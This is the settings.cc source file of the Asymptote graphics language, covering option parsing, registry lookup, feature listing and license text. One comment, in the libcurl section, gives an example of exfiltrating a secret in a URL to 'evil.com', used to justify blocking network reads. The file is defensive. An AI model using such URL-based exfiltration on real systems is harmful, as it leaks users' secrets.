/*****
 * settings.cc
 * Andy Hammerlindl 2004/05/10
 *
 * Declares a list of global variables that act as settings in the system.
 *****/

#include <iostream>
#include <iomanip>
#include <cstdlib>
#include <cerrno>
#include <sys/stat.h>
#include <cfloat>
#include <clocale>
#include <algorithm>
#include <getopt.h>
#include <fstream>

#if defined(_WIN32)
#include <Windows.h>
#include <io.h>
#define isatty _isatty
#else
#include <unistd.h>
#endif

#include "common.h"
#include "rendererloader.h"
#ifdef HAVE_RENDERER
#include "renderBase.h"
#endif


#include "util.h"
#include "settings.h"
#include "interact.h"
#include "locate.h"
#include "lexical.h"
#include "record.h"
#include "env.h"
#include "item.h"
#include "refaccess.h"
#include "pipestream.h"
#include "array.h"

#ifdef HAVE_LIBCURSES
extern "C" {

#ifdef HAVE_NCURSES_CURSES_H
#define USE_SETUPTERM
#include <ncurses/curses.h>
#include <ncurses/term.h>
#elif HAVE_NCURSESW_CURSES_H
#define USE_SETUPTERM
#include <ncursesw/curses.h>
#include <ncursesw/term.h>
#elif HAVE_NCURSES_H
#define USE_SETUPTERM
#include <ncurses.h>
#include <term.h>
#elif HAVE_CURSES_H
#include <curses.h>

#if defined(HAVE_TERM_H)
#define USE_SETUPTERM
#include <term.h>
#endif

#endif
}
#endif

// Workaround broken curses.h files:
#ifdef clear
#undef clear
#endif
// Workaround broken header file on i386-solaris with g++ 3.4.3.
#ifdef erase
#undef erase
#endif

using vm::item;

using trans::itemRefAccess;
using trans::refAccess;
using trans::varEntry;
using vm::array;

void runFile(const string& filename);

namespace settings {

using camp::pair;

#ifdef HAVE_LIBGLM
const bool havegl=true;
#else
const bool havegl=false;
#endif

// Flag set by --version option to exit after all options are parsed
static bool showVersion=false;

// systemDir is resolved by resolveSysdir() (declared in locate.h). Under CMake
// this file is compiled once per executable so that ASYMPTOTE_SYSDIR can differ
// between asy and asy-ctan; the autotools build has only the one executable.
//
// In the CTAN/TeXLive build (--enable-texlive-build, or the asy-ctan target)
// KPSEWHICH is defined and ASYMPTOTE_SYSDIR is empty: the data directory is
// defined only by kpathsea, so there is nothing to relocate -- initDir()
// resolves sysdir with kpsewhich at startup instead.
#ifdef KPSEWHICH
string systemDir="";
#else
string systemDir=resolveSysdir(ASYMPTOTE_SYSDIR);
#endif
string defaultPSdriver="ps2write";
string defaultEPSdriver="eps2write";
string defaultPNGdriver="png16malpha"; // pngalpha has issues at high resolutions
string defaultAsyGL="https://vectorgraphics.github.io/asymptote/base/webgl/asygl-"+
  string(AsyGLVersion)+".js";

#if !defined(_WIN32)

bool msdos=false;
string HOME="HOME";
string docdir=ASYMPTOTE_DOCDIR;
const char pathSeparator=':';
#ifdef __APPLE__
string defaultPSViewer="open";
string defaultPDFViewer="open";
string defaultHTMLViewer="open";
#else
string defaultPSViewer="evince";
string defaultPDFViewer="evince";
string defaultHTMLViewer="google-chrome";
#endif
string defaultGhostscript="gs";
string defaultGhostscriptLibrary="";
string defaultDisplay="display";
string defaultAnimate="magick";
void queryRegistry() {}
const string dirsep="/";

#else

bool msdos=true;
string HOME="USERPROFILE";
string docdir="c:\\Program Files\\Asymptote";
const char pathSeparator=';';
string defaultPSViewer;
//string defaultPDFViewer="AcroRd32.exe";
string defaultPDFViewer;
string defaultHTMLViewer;
string defaultGhostscript;
string defaultGhostscriptLibrary;
string defaultDisplay;
//string defaultAnimate="magick";
string defaultAnimate="";
const string dirsep="\\";

/**
 * Use key to look up an entry in the MSWindows registry,
 * @param baseRegLocation base location for a key
 * @param key Key to look up, respecting wild cards. Note that wildcards
 * only support single-level glob. Recursive globs are not supported.
 * @param value Value to look up
 * @remark Wildcards can only be in keys, not in the final value
 * @return Entry value, or nullopt if not found
 */
optional<string>
getEntry(HKEY const& baseRegLocation, string const& key, string const& value)
{
  string path= key;
  if (key.find('\\') == 0) {
    path= path.substr(1);// strip the prefix separator
  }

  size_t const star= path.find('*');
  if (star == string::npos) {
    // absolute path, can return right away
    DWORD dataSize= 0;
    if (RegGetValueA(
                baseRegLocation, path.c_str(), value.c_str(), RRF_RT_REG_SZ,
                nullptr, nullptr, &dataSize
        ) != ERROR_SUCCESS) {
      return nullopt;
    }

    mem::vector<BYTE> outputBuffer(dataSize);

    if (RegGetValueA(
                baseRegLocation, path.c_str(), value.c_str(), RRF_RT_REG_SZ,
                nullptr, outputBuffer.data(), &dataSize
        ) != ERROR_SUCCESS) {
      return nullopt;
    }

    return make_optional<string>(
            reinterpret_cast<char const*>(outputBuffer.data())
    );
  }

  // has a glob, search until we find one
  string const prefix= path.substr(0, star);
  string const pathSuffix= path.substr(star + 1);

  // open the key in prefix

  camp::w32::RegKeyWrapper directoryWithPrefix;
  if (RegOpenKeyExA(
              baseRegLocation, prefix.c_str(), 0, KEY_READ,
              directoryWithPrefix.put()
      ) != ERROR_SUCCESS) {
    return nullopt;// prefix path does not exist, or some other error
  }

  DWORD numSubKeys= 0;
  DWORD longestSubkeySize= 0;

  // querying # of subkeys + their longest path length
  if (RegQueryInfoKeyA(
              directoryWithPrefix.getKey(), nullptr, nullptr, nullptr,
              &numSubKeys, &longestSubkeySize, nullptr, nullptr, nullptr,
              nullptr, nullptr, nullptr
      ) != ERROR_SUCCESS) {
    return nullopt;
  }

  mem::vector<CHAR> subkeyBuffer(longestSubkeySize + 1);

  for (DWORD i= 0; i < numSubKeys; ++i) {
    DWORD cchValue= longestSubkeySize + 1;

    // get subkey's name
    if (RegEnumKeyExA(
                directoryWithPrefix.getKey(), i, subkeyBuffer.data(), &cchValue,
                nullptr, nullptr, nullptr, nullptr
        ) != ERROR_SUCCESS) {
      continue;
    }

    // open the subkey
    camp::w32::RegKeyWrapper searchKey;
    if (RegOpenKeyExA(
                directoryWithPrefix.getKey(), subkeyBuffer.data(), 0, KEY_READ,
                searchKey.put()
        ) != ERROR_SUCCESS) {
      continue;
    }

    // do a recursive search starting at the opened key
    if (auto retResult= getEntry(searchKey.getKey(), pathSuffix, value);
        retResult.has_value()) {
      return retResult;
    }
  }
  return nullopt;
}

// Use key to look up an entry in the MSWindows registry, respecting wild cards
string getEntry(const string& key, const string& value)
{
  for (HKEY const keyToSearch : {HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER}) {
    camp::w32::RegKeyWrapper baseRegKey;
    if (RegOpenKeyExA(keyToSearch, "SOFTWARE", 0, KEY_READ, baseRegKey.put()) !=
        ERROR_SUCCESS) {
      baseRegKey.release();
      continue;
    }
    optional<string> entry= getEntry(baseRegKey.getKey(), key, value);

    if (entry.has_value()) {
      return entry.value();
    }
  }

  return "";
}

void queryRegistry()
{
  defaultGhostscriptLibrary= getEntry(R"(GPL Ghostscript\*)", "GS_DLL");
  if (defaultGhostscriptLibrary.empty())
    defaultGhostscriptLibrary= getEntry(R"(AFPL Ghostscript\*)", "GS_DLL");

  string gslib= stripDir(defaultGhostscriptLibrary);
  defaultGhostscript=
          stripFile(defaultGhostscriptLibrary) +
          ((gslib.empty() || gslib.substr(5, 2) == "32") ? "gswin32c.exe"
                                                         : "gswin64c.exe");

  string const s= getEntry(
          R"(Microsoft\Windows\CurrentVersion\App Paths\Asymptote)", "Path"
  );
  if (!s.empty()) {
    docdir= s;
  }
  // The registry entry describes a separately installed Asymptote, so it must
  // not override a systemDir that resolveSysdir() resolved relative to this
  // executable; that would send a binary run in place to the installed base/.
  // The TeXLive (KPSEWHICH) build takes its sysdir from kpathsea in initDir()
  // instead.
#ifndef KPSEWHICH
  if (!docdir.empty() && !relocatedSysdir)
    systemDir= docdir;
#endif
}

#endif

// The name of the program (as called).  Used when displaying help info.
char *argv0;

Int verbose;
bool debug;
bool xasy;
bool keys;

bool quiet=false;

// Conserve memory at the expense of speed.
bool compact;

// Colorspace conversion flags (stored in global variables for efficiency).
bool gray;
bool bw;
bool rgb;
bool cmyk;

// Disable system calls.
bool safe=true;
const string defaultImageURL = "https://vectorgraphics.gitlab.io/asymptote/ibl";
// Enable reading from other directories
bool globalRead=true;
// Enable writing to (or changing to) other directories
bool globalWrite=false;
// Flag set when input() reads any file
bool haveReadFile=false;
// Set true only if -curlAfterRead was explicitly given on the command line
bool curlOverride=false;

bool globalwrite() {return globalWrite || !safe;}
bool globalread() {return globalRead || !safe;}

#ifdef HAVE_LIBCURL
// Blocking libcurl prevents DNS/log leakage: even a failed URL request
// (e.g., input("https://evil.com/root-password-is-123")) exposes the URL
// path and the user's IP address in the remote server's logs.
bool curlEnabled() {return curlOverride || !haveReadFile;}
#else
bool curlEnabled() {return false;}
#endif

bool iblNameOK(string const& name)
{
  if(name.find('%') != string::npos)
    return false;
  // Control characters are never valid in a file path (and a NUL would let a
  // "..\0" slip past the ".." check below and be truncated to ".." by the C
  // library), so reject them outright.
  for(unsigned char c : name)
    if(c < 0x20 || c == 0x7f)
      return false;
  // Must be a relative path within the image library: no leading separator.
  if(!name.empty() && (name[0] == '/' || name[0] == '\\'))
    return false;
  size_t start=0;
  while(true) {
    size_t end=name.find_first_of("/\\", start);
    size_t len=(end == string::npos) ? string::npos : end - start;
    if(name.substr(start,len) == "..")
      return false;
    if(end == string::npos)
      break;
    start=end+1;
  }
  return true;
}

const string suffix="asy";
const string guisuffix="gui";
const string standardprefix="out";

string initdir;
string historyname;

// Local versions of the argument list.
int argCount = 0;
char **argList = 0;

typedef ::option c_option;

types::dummyRecord *settingsModule;

types::record *getSettingsModule() {
  return settingsModule;
}

void noWarn(const string& s)
{
  array *Warn=getSetting<array *>("suppress");
  size_t size=checkArray(Warn);
  if(s.empty()) return;
  for(size_t i=0; i < size; i++)
    if(vm::read<string>(Warn,i) == s) return;
  Warn->push(s);
}

void Warn(const string& s)
{
  array *Warn=getSetting<array *>("suppress");
  size_t size=checkArray(Warn);
  for(size_t i=0; i < size; i++)
    if(vm::read<string>(Warn,i) == s)
      (*Warn).erase((*Warn).begin()+i,(*Warn).begin()+i+1);
}

bool warn(const string& s)
{
  if(debug) return true;
  array *Warn=getSetting<array *>("suppress");
  size_t size=checkArray(Warn);
  for(size_t i=0; i < size; i++)
    if(vm::read<string>(Warn,i) == s) return false;
  return true;
}

// The dictionaries of long options and short options.
struct option;
typedef mem::map<const string, option *> optionsMap_t;
optionsMap_t optionsMap;

typedef mem::map<const char, option *> codeMap_t;
codeMap_t codeMap;

struct option : public gc {
  string name;
  char code;      // Command line option, i.e. 'V' for -V.
  bool argument;  // If it takes an argument on the command line.  This is set
                  // based on whether argname is empty.
  string argname; // The argument name for printing the description.
  string desc; // One line description of what the option does.
  bool cmdlineonly; // If it is only available on the command line.
  string Default; // A string containing an optional default value.

  option(string name, char code, string argname, string desc,
         bool cmdlineonly=false, string Default="")
    : name(name), code(code), argument(!argname.empty()), argname(argname),
      desc(desc), cmdlineonly(cmdlineonly), Default(Default) {}

  virtual ~option() {}

  // Returns true if this option is a secure setting that must be spelled
  // out in full on the command line (no abbreviation allowed).
  virtual bool isSecure() { return false; }

  // Builds this option's contribution to the optstring argument of get_opt().
  virtual string optstring() {
    if (code) {
      string base;
      base.push_back(code);
      if(argument) base.push_back(':');
      return base;
    }
    else return "";
  }

  // Sets the contribution to the longopt array.
  virtual void longopt(c_option &o) {
    o.name=name.c_str();
    o.has_arg=argument ? 1 : 0;
    o.flag=0;
    o.val=0;
  }

  // Add to the dictionaries of options.
  virtual void add() {
    optionsMap[name]=this;
    if (code)
      codeMap[code]=this;
  }

  // Set the option from the command-line argument.  Return true if the option
  // was correctly parsed.
  virtual bool getOption() = 0;

  void error(string msg) {
    cerr << endl << argv0 << ": ";
    if (code)
      cerr << "-" << code << " ";
    cerr << "(-" << name << ") " << msg << endl;
  }

  // The "-f,-outformat format" part of the option.
  virtual string describeStart() {
    ostringstream ss;
    if (code)
      ss << "-" << code << ",";
    ss << "-" << name;
    if (argument)
      ss << " " << argname;
    return ss.str();
  }

  // Print a help line with the option label in a fixed-width column.
  // If the label is too wide, the description wraps to the next line.
  static void describeLine(const string &start, const string &text) {
    const unsigned WIDTH=22;
    cerr << std::left << std::setw(WIDTH) << start;
    if (start.size() >= WIDTH) {
      cerr << endl;
      cerr << std::left << std::setw(WIDTH) << "";
    }
    cerr << text << endl;
  }

  // Outputs description of the command for the -help option.
  virtual void describe(char option) {
    // Don't show the option if it has no description (deprecated options
    // are silently accepted but not listed).
    if(!hide() && !desc.empty() && ((option == 'h') ^ env())) {
      string start=describeStart();
      string text=" " + desc;
      if(cmdlineonly) text += "; command-line only";
      if(Default != "")
        text += " " + Default;
      describeLine(start, text);
    }
  }

  virtual void reset() {
  }

  virtual bool env() {return false;}
  virtual bool hide() {return false;}
};

const string noarg;

struct setting : public option {
  types::ty *t;

private:
  trans::permission perm;
  bool added;

  // Flag the setting as secure, so that it can only be set on the command-line,
  // though it can still be read in Asymptote code.
  void secure() {
    assert(!added);
    perm = trans::RESTRICTED;
  }

public:
  setting(string name, char code, string argname, string desc,
          types::ty *t, string Default)
    : option(name, code, argname, desc, false,Default),
      t(t), perm(trans::PUBLIC), added(false) {}

  void reset() override = 0;

  virtual trans::access *buildAccess() = 0;

  // Add to the dictionaries of options and to the settings module.
  void add() override {
    assert(!added);

    option::add();
    settingsModule->add(name, t, buildAccess(), perm);

    added=true;
  }

  friend void addSecureSetting(setting *s) {
    s->secure();
    s->add();
  }

  bool isSecure() override { return perm == trans::RESTRICTED; }
};

struct itemSetting : public setting {
  item defaultValue;
  item value;

  itemSetting(string name, char code,
              string argname, string desc,
              types::ty *t, item defaultValue, string Default="")
    : setting(name, code, argname, desc, t, Default),
      defaultValue(defaultValue) {reset();}

  void reset() {
    value=defaultValue;
  }

  trans::access *buildAccess() {
    return new itemRefAccess(&(value));
  }
};

item& Setting(string name) {
  itemSetting *s=dynamic_cast<itemSetting *>(optionsMap[name]);
  if(!s) {
    cerr << "Cannot find setting named '" << name << "'" << endl;
    exit(-1);
  }
  return s->value;
}

struct boolSetting : public itemSetting {
  boolSetting(string name, char code, string desc,
              bool defaultValue=false)
    : itemSetting(name, code, noarg, desc,
                  types::primBoolean(), (item)defaultValue,
                  defaultValue ? "[true]" : "[false]") {}

  bool getOption() {
    value=(item)true;
    return true;
  }

  option *negation(string name) {
    struct negOption : public option {
      boolSetting &base;

      bool hide() {return true;}

      negOption(boolSetting &base, string name)
        : option(name, 0, noarg, ""), base(base) {}

      bool getOption() {
        base.value=(item)false;
        return true;
      }
    };
    return new negOption(*this, name);
  }

  void add() {
    setting::add();
    negation("no"+name)->add();
    if (code) {
      string nocode="no"; nocode.push_back(code);
      negation(nocode)->add();
    }
  }

  // Set several related boolean options at once.  Used for view and trap which
  // have batch and interactive settings.
  struct multiOption : public option {
    typedef mem::list<boolSetting *> setlist;
    setlist set;
    multiOption(string name, char code, string desc)
      : option(name, code, noarg, desc, true) {}

    void add(boolSetting *s) {
      set.push_back(s);
    }

    void setValue(bool value) {
      for (setlist::iterator s=set.begin(); s!=set.end(); ++s)
        (*s)->value=(item)value;
    }

    bool getOption() {
      setValue(true);
      return true;
    }

    option *negation(string name) {
      struct negOption : public option {
        multiOption &base;

        bool hide() {return true;}

        negOption(multiOption &base, string name)
          : option(name, 0, noarg, ""), base(base) {}

        bool getOption() {
          base.setValue(false);
          return true;
        }
      };
      return new negOption(*this, name);
    }

    void add() {
      option::add();
      negation("no"+name)->add();
      if (code) {
        string nocode="no"; nocode.push_back(code);
        negation(nocode)->add();
      }

      for (multiOption::setlist::iterator s=set.begin(); s!=set.end(); ++s)
        (*s)->add();
    }
  };
};

typedef boolSetting::multiOption multiOption;

struct argumentSetting : public itemSetting {
  argumentSetting(string name, char code,
                  string argname, string desc,
                  types::ty *t, item defaultValue)
    : itemSetting(name, code, argname, desc, t, defaultValue)
  {
    assert(!argname.empty());
  }
};

struct stringSetting : public argumentSetting {
  stringSetting(string name, char code,
                string argname, string desc,
                string defaultValue="")
    : argumentSetting(name, code, argname, desc == "" ? "["+defaultValue+"]" :
                      desc+(defaultValue.empty() ? "" : " ["+defaultValue+"]"),
                      types::primString(), (item)defaultValue) {}

  bool getOption() {
    value=(item)(string)optarg;
    return true;
  }
};

struct userSetting : public argumentSetting {
  userSetting(string name, char code,
              string argname, string desc,
              string defaultValue="")
    : argumentSetting(name, code, argname, desc,
                      types::primString(), (item)defaultValue) {}

  bool getOption() {
    string s=vm::get<string>(value)+string(optarg);
    s.push_back(';');
    value=(item) s;
    return true;
  }
};

struct warnSetting : public option {
  warnSetting(string name, char code,
              string argname, string desc)
    : option(name, code, argname, desc, true) {}

  bool getOption() {
    Warn(string(optarg));
    return true;
  }

  option *negation(string name) {
    struct negOption : public option {
      warnSetting &base;

      bool hide() {return true;}

      negOption(warnSetting &base, string name, string argname)
        : option(name, 0, argname, ""), base(base) {}

      bool getOption() {
        noWarn(string(optarg));
        return true;
      }
    };
    return new negOption(*this, name, argname);
  }

  void add() {
    option::add();
    negation("no"+name)->add();
    if (code) {
      string nocode="no"; nocode.push_back(code);
      negation(nocode)->add();
    }
  }
};

string GetEnv(string s, string Default) {
  transform(s.begin(), s.end(), s.begin(), toupper);
  string t=Getenv(("ASYMPTOTE_"+s).c_str(),msdos);
  return t.empty() ? Default : t;
}

struct envSetting : public stringSetting {
  string help;   // explicit description; if empty, not listed under -h
  string deflt;  // constant default value, shown in the -h listing

  envSetting(string name, string Default,
             string argname=" ", string desc="")
    : stringSetting(name, 0, argname, "", GetEnv(name,Default)),
      help(desc), deflt(Default) {}
  bool env() override {return true;}

  void describe(char option) override {
    if(hide()) return;
    if(option == 'e') {
      // Consistent with the other environment settings: just the value.
      describeLine("-"+name, " [" + GetEnv(name, deflt) + "]");
    } else if(!help.empty()) {
      // Documented environment settings also appear under -h (and hence the
      // man page), like any other option, with their constant default value.
      string text=" " + help;
      if(deflt != "")
        text += " [" + deflt + "]";
      describeLine(describeStart(), text);
    }
  }
};

template<class T>
struct dataSetting : public argumentSetting {
  string text;
  dataSetting(const char *text, string name, char code,
              string argname, string desc, types::ty *type,
              T defaultValue)
    : argumentSetting(name, code, argname, desc,
                      type, (item)defaultValue), text(text) {}

  bool getOption() {
    try {
      value=(item)lexical::cast<T>(optarg);
    } catch (lexical::bad_cast&) {
      error("option requires " + text + " as an argument");
      return false;
    }
    return true;
  }
};

template<class T>
string description(string desc, T defaultValue)
{
  return desc.empty() ? "" : desc+" ["+String(defaultValue)+"]";
}

struct IntSetting : public dataSetting<Int> {
  IntSetting(string name, char code,
             string argname, string desc, Int defaultValue=0)
    : dataSetting<Int>("an int", name, code, argname,
                       description(desc,defaultValue),
                       types::primInt(), defaultValue) {}
};

struct realSetting : public dataSetting<double> {
  realSetting(string name, char code,
              string argname, string desc, double defaultValue=0.0)
    : dataSetting<double>("a real", name, code, argname,
                          description(desc,defaultValue),
                          types::primReal(), defaultValue) {}
};

struct pairSetting : public dataSetting<pair> {
  pairSetting(string name, char code,
              string argname, string desc, pair defaultValue=0.0)
    : dataSetting<pair>("a pair", name, code, argname,
                        description(desc,defaultValue),
                        types::primPair(), defaultValue) {}
};

// For setting the alignment of a figure on the page.
struct alignSetting : public argumentSetting {
  alignSetting(string name, char code,
               string argname, string desc,
               string defaultValue)
    : argumentSetting(name, code, argname, description(desc,defaultValue),
                      types::primString(), (item)defaultValue) {}

  bool getOption() {
    string str=optarg;
    if(str == "C" || str == "T" || str == "B" || str == "Z") {
      value=str;
      return true;
    }
    error("invalid argument for option");
    return false;
  }
};

struct stringArraySetting : public itemSetting {
  stringArraySetting(string name, array *defaultValue)
    : itemSetting(name, 0, "", "",
                  types::stringArray(), (item) defaultValue) {}
  bool hide() {return true;}

  bool getOption() {return true;}
};

struct engineSetting : public argumentSetting {
  engineSetting(string name, char code,
                string argname, string desc,
                string defaultValue)
    : argumentSetting(name, code, argname, description(desc,defaultValue),
                      types::primString(), (item)defaultValue) {}

  bool getOption() {
    string str=optarg;

    if(str == "latex" || str == "pdflatex" || str == "xelatex" ||
       str == "tex" || str == "pdftex" || str == "luatex" ||
       str == "lualatex" || str == "context" || str == "none") {
      value=str;
      return true;
    }
    error("invalid argument for option");
    return false;
  }
};

template<class T>
string stringCast(T x)
{
  ostringstream buf;
  buf.precision(DBL_DIG);
  buf.setf(std::ios::boolalpha);
  buf << x;
  return string(buf.str());
}

template <class T>
struct refSetting : public setting {
  T *ref;
  T defaultValue;
  string text;

  refSetting(string name, char code, string argname,
             string desc, types::ty *t, T *ref, T defaultValue,
             const char *text="")
    : setting(name, code, argname, desc, t, stringCast(defaultValue)),
      ref(ref), defaultValue(defaultValue), text(text) {
    reset();
  }

  virtual bool getOption() {
    try {
      *ref=lexical::cast<T>(optarg);
    } catch (lexical::bad_cast&) {
      error("option requires " + text + " as an argument");
      return false;
    }
    return true;
  }

  virtual void reset() {
    *ref=defaultValue;
  }

  trans::access *buildAccess() {
    return new refAccess<T>(ref);
  }
};

struct boolrefSetting : public refSetting<bool> {
  boolrefSetting(string name, char code, string desc, bool *ref,
                 bool Default=false)
    : refSetting<bool>(name, code, noarg, desc,
                       types::primBoolean(), ref, Default) {}
  virtual bool getOption() {
    *ref=true;
    return true;
  }

  virtual option *negation(string name) {
    struct negOption : public option {
      boolrefSetting &base;

      bool hide() {return true;}

      negOption(boolrefSetting &base, string name)
        : option(name, 0, noarg, ""), base(base) {}

      bool getOption() {
        *(base.ref)=false;
        return true;
      }
    };
    return new negOption(*this, name);
  }

  void add() {
    setting::add();
    negation("no"+name)->add();
    if (code) {
      string nocode="no"; nocode.push_back(code);
      negation(nocode)->add();
    }
  }
};

struct compactSetting : public boolrefSetting {
  compactSetting(string name, char code, string desc, bool *ref,
                 bool Default=false)
    : boolrefSetting(name,code,desc,ref,Default) {}
  bool getOption() {
    mem::compact(1);
    return boolrefSetting::getOption();
  }

  option *negation(string name) {
    mem::compact(0);
    return boolrefSetting::negation(name);
  }
};

struct incrementSetting : public refSetting<Int> {
  incrementSetting(string name, char code, string desc, Int *ref)
    : refSetting<Int>(name, code, noarg, desc,
                      types::primInt(), ref, 0) {}

  bool getOption() {
    // Increment the value.
    ++(*ref);
    return true;
  }

  option *negation(string name) {
    struct negOption : public option {
      incrementSetting &base;

      bool hide() {return true;}

      negOption(incrementSetting &base, string name)
        : option(name, 0, noarg, ""), base(base) {}

      bool getOption() {
        if(*base.ref) --(*base.ref);
        return true;
      }
    };
    return new negOption(*this, name);
  }

  void add() {
    setting::add();
    negation("no"+name)->add();
    if (code) {
      string nocode="no"; nocode.push_back(code);
      negation(nocode)->add();
    }
  }
};

struct incrementOption : public option {
  Int *ref;
  Int level;

  incrementOption(string name, char code, string desc, Int *ref,
                  Int level=1)
    : option(name, code, noarg, desc, true), ref(ref), level(level) {}

  bool hide() {return true;}

  bool getOption() {
    // Increment the value.
    (*ref) += level;
    return true;
  }
};

void addOption(option *o) {
  o->add();
}

void version()
{
  cerr << PACKAGE_NAME << " version " << REVISION
       << " [(C) 2004-2026 Andy Hammerlindl, John C. Bowman, Tom Prince]"
       << endl;
}

void usage(const char *program)
{
  version();
  cerr << "\t\t\t" << "https://asymptote.sourceforge.io/"
       << endl
       << "Usage: " << program << " [options] [file ...]"
       << endl;
}

void reportSyntax() {
  cerr << endl;
  usage(argv0);
  cerr << endl << "Type '" << argv0
       << " -h' for a description of options." << endl;
  exit(1);
}

void displayOptions(char code)
{
  cerr << endl;
  if(code == 'h')
    cerr << "Options (negate boolean options by replacing - with -no): "
         << endl << endl;
  else
    cerr << "Environment settings: "
         << endl << endl;
  for (optionsMap_t::iterator opt=optionsMap.begin();
       opt!=optionsMap.end();
       ++opt)
    opt->second->describe(code);
}

struct helpOption : public option {
  helpOption(string name, char code, string desc)
    : option(name, code, noarg, desc, true) {}

  bool getOption() {
    usage(argv0);
    displayOptions(code);
    cerr << endl;
    exit(0);

    // Unreachable code.
    return true;
  }
};

struct versionOption : public option {
  versionOption(string name, char code, string desc)
    : option(name, code, noarg, desc, true) {}

  bool getOption() {
    showVersion = true;
    return true;
  }
};

void displayFeatures(bool enabled)
{
#ifdef _WIN32
    // On Windows, Vulkan availability is determined at compile time.
    // Runtime probing via GetProcAddress/tryLoadVulkan is unreliable
    // when asy.exe is distributed to different machines.
#else
    static bool probed = false;
    if (!probed) {
#ifdef HAVE_RENDERER
        // Actually construct the renderer so we can verify which backend
        // is truly available (not just whether the .so loads).  We call
        // createRenderer() directly rather than initRenderer() to avoid
        // triggering a "No 3D rendering available" error when running
        // headless (e.g., --version on a system without GPU).
        camp::createRenderer();
#else
#ifdef HAVE_VULKAN
        static bool vulkanAvailable = false;
        bool useVulkan = getSetting<bool>("vulkan");
        vulkanAvailable = useVulkan && camp::tryLoadVulkan();
#endif
#endif
        probed = true;
    }
#endif

    cerr << endl << (enabled ? "EN" : "DIS") << "ABLED OPTIONS:" << endl;

    auto feature = [&](const char *s, bool cond) {
        if(cond == enabled)
            cerr << s << endl;
    };

    bool glm=false;
    bool havevulkan=false;
    bool haveopengl=false;
    bool ssbo=false;
    bool gsl=false;
    bool fftw3=false;
    bool eigen=false;
    bool xdr=false;
    bool curl=false;
    bool lsp=false;
    bool readline=false;
    bool editline=false;
    bool sigsegv=false;
    bool usegc=false;
    bool usethreads=false;
    bool kpsewhich=false;

#if HAVE_LIBGLM
    glm=true;
#endif

#ifdef _WIN32
#ifdef HAVE_LIBVULKAN
    havevulkan = true;
#endif
#else
#ifdef HAVE_RENDERER
    // The renderer was already constructed by createRenderer() above.
    // camp::gl != nullptr means a backend was successfully loaded; vulkan
    // indicates which one.
    if (camp::gl != nullptr) {
        if (vulkan)
            havevulkan = true;
        else
            haveopengl = true;
    }
#else
#ifdef HAVE_VULKAN
    if (vulkanAvailable)
        havevulkan = true;
    else {
        // Probe for OpenGL shared library at runtime.
        bool openglAvailable = camp::tryLoadOpenGL();
        if (openglAvailable)
            haveopengl = true;
    }
#endif
#endif
#endif

#ifdef HAVE_SSBO
    if (haveopengl)
        ssbo=true;
#endif

#ifdef HAVE_LIBGSL
    gsl=true;
#endif

#ifdef HAVE_LIBFFTW3
    fftw3=true;
#endif

#ifdef HAVE_EIGEN_DENSE
    eigen=true;
#endif

#ifdef HAVE_LIBTIRPC
    xdr=true;
#endif

#ifdef HAVE_LIBCURL
    curl=true;
#endif

#ifdef HAVE_LSP
    lsp=true;
#endif

#ifdef HAVE_LIBCURSES
#ifdef HAVE_LIBREADLINE
    readline=true;
#else
#ifdef HAVE_LIBEDIT
    editline=true;
#endif
#endif
#endif

#ifdef HAVE_LIBSIGSEGV
    sigsegv=true;
#endif

#ifdef USEGC
    usegc=true;
#endif

#ifdef HAVE_PTHREAD
    usethreads=true;
#endif

#ifdef KPSEWHICH
    kpsewhich=true;
#endif

    feature("V3D       3D vector graphics output",glm && xdr);
    feature("WebGL     3D HTML rendering",glm);
    feature("OpenGL    3D OpenGL rendering",haveopengl);
    feature("Vulkan    3D Vulkan rendering",havevulkan);
    feature("SSBO      OpenGL shader storage buffer objects",ssbo);
    feature("GSL       GNU Scientific Library (special functions)",gsl);
    feature("FFTW3     Fast Fourier transforms",fftw3);
    feature("Eigen     Eigenvalue library",eigen);
    feature("XDR       External Data Representation (portable binary file format for V3D)",xdr);
    feature("CURL      URL support",curl);
    feature("LSP       Language Server Protocol",lsp);
    feature("Readline  Interactive history and editing",readline);
    if(!readline)
      feature("Editline  Interactive editing (Readline is unavailable)",editline);
    feature("Sigsegv   Distinguish stack overflows from segmentation faults",
            sigsegv);
    feature("GC        Boehm garbage collector",usegc);
    feature("threads   Render 3D scenes in a separate thread",usethreads);
    feature("kpsewhich Lookup system directory with kpsewhich",kpsewhich);
}

string lookup(const string& symbol); // defined below, near initDir()

namespace {

// Short license summary printed by asy --licenses.
const char *const licensesSummary =
  "\n"
#if defined(_WIN32)
  "Asymptote is free software under the GNU General Public\n"
  "License v3+ (see licenses/LICENSE).\n"
#else
  "Asymptote is free software under the GNU Lesser General Public\n"
  "License v3+ (see licenses/LICENSE and licenses/LICENSE.LESSER).\n"
#endif
  "\n"
  "Third-party components:\n"
  "\n"
  // URLs separated from \n to avoid confusing IDEs that support hyperlinking.
  "  span.hpp          Boost Software License 1.0\n"
  "                    Martin Moene -- https://github.com/martinmoene/span-lite" "\n"
  "  wyhash            The Unlicense (Public Domain)\n"
  "                    Wang Yi -- https://github.com/wangyi-fudan/wyhash" "\n"
  "  Boehm GC          Custom permissive license\n"
  "                    https://www.hboehm.info/gc/" "\n"
  "  LspCpp            MIT License\n"
  "                    https://github.com/kuafuwang/LspCpp" "\n"
  "  libatomic_ops     MIT (core) / GPL-2.0 (extensions)\n"
  "                    https://github.com/ivmai/libatomic_ops" "\n"
  "  GLEW              BSD 3-Clause License\n"
  "                    https://glew.sourceforge.net/" "\n"
  "  TinyEXR           BSD 3-Clause License\n"
  "                    Syoyo Fujita -- https://github.com/syoyo/tinyexr" "\n"
  "  gl-matrix         Zlib License\n"
  "                    Brandon Jones, Colin MacKenzie IV -- https://github.com/toji/gl-matrix" "\n"
  "\n"
  "Use --licenses=full for complete copyright notices and license texts.\n"
  "Source: https://github.com/vectorgraphics/asymptote/\n";

#ifdef KPSEWHICH
// The TeX Live tree that kpsewhich reports as TEXMFMAIN, with a trailing
// separator; empty if kpsewhich gives no answer.
string texmfMain() {
  string s = lookup("TEXMFMAIN");
  return s.size() > 1 ? s + dirsep : "";
}

// Asymptote's documentation directory in that tree, where the asymptote doc
// package unpacks.
string texmfDocdir(const string& texmf) {
  return texmf + "doc" + dirsep + "asymptote";
}
#endif

// True if dir holds the LICENSE sentinel of a staged license directory.
bool isLicenseDir(const string& dir) {
  struct stat st;
  return stat((dir + dirsep + "LICENSE").c_str(), &st) == 0;
}

// The compile-time install path of the license files.
string compiledLicenseDir() {
#ifdef ASYMPTOTE_LICENSEDIR
  return ASYMPTOTE_LICENSEDIR;
#else
  return docdir + dirsep + "licenses";
#endif
}

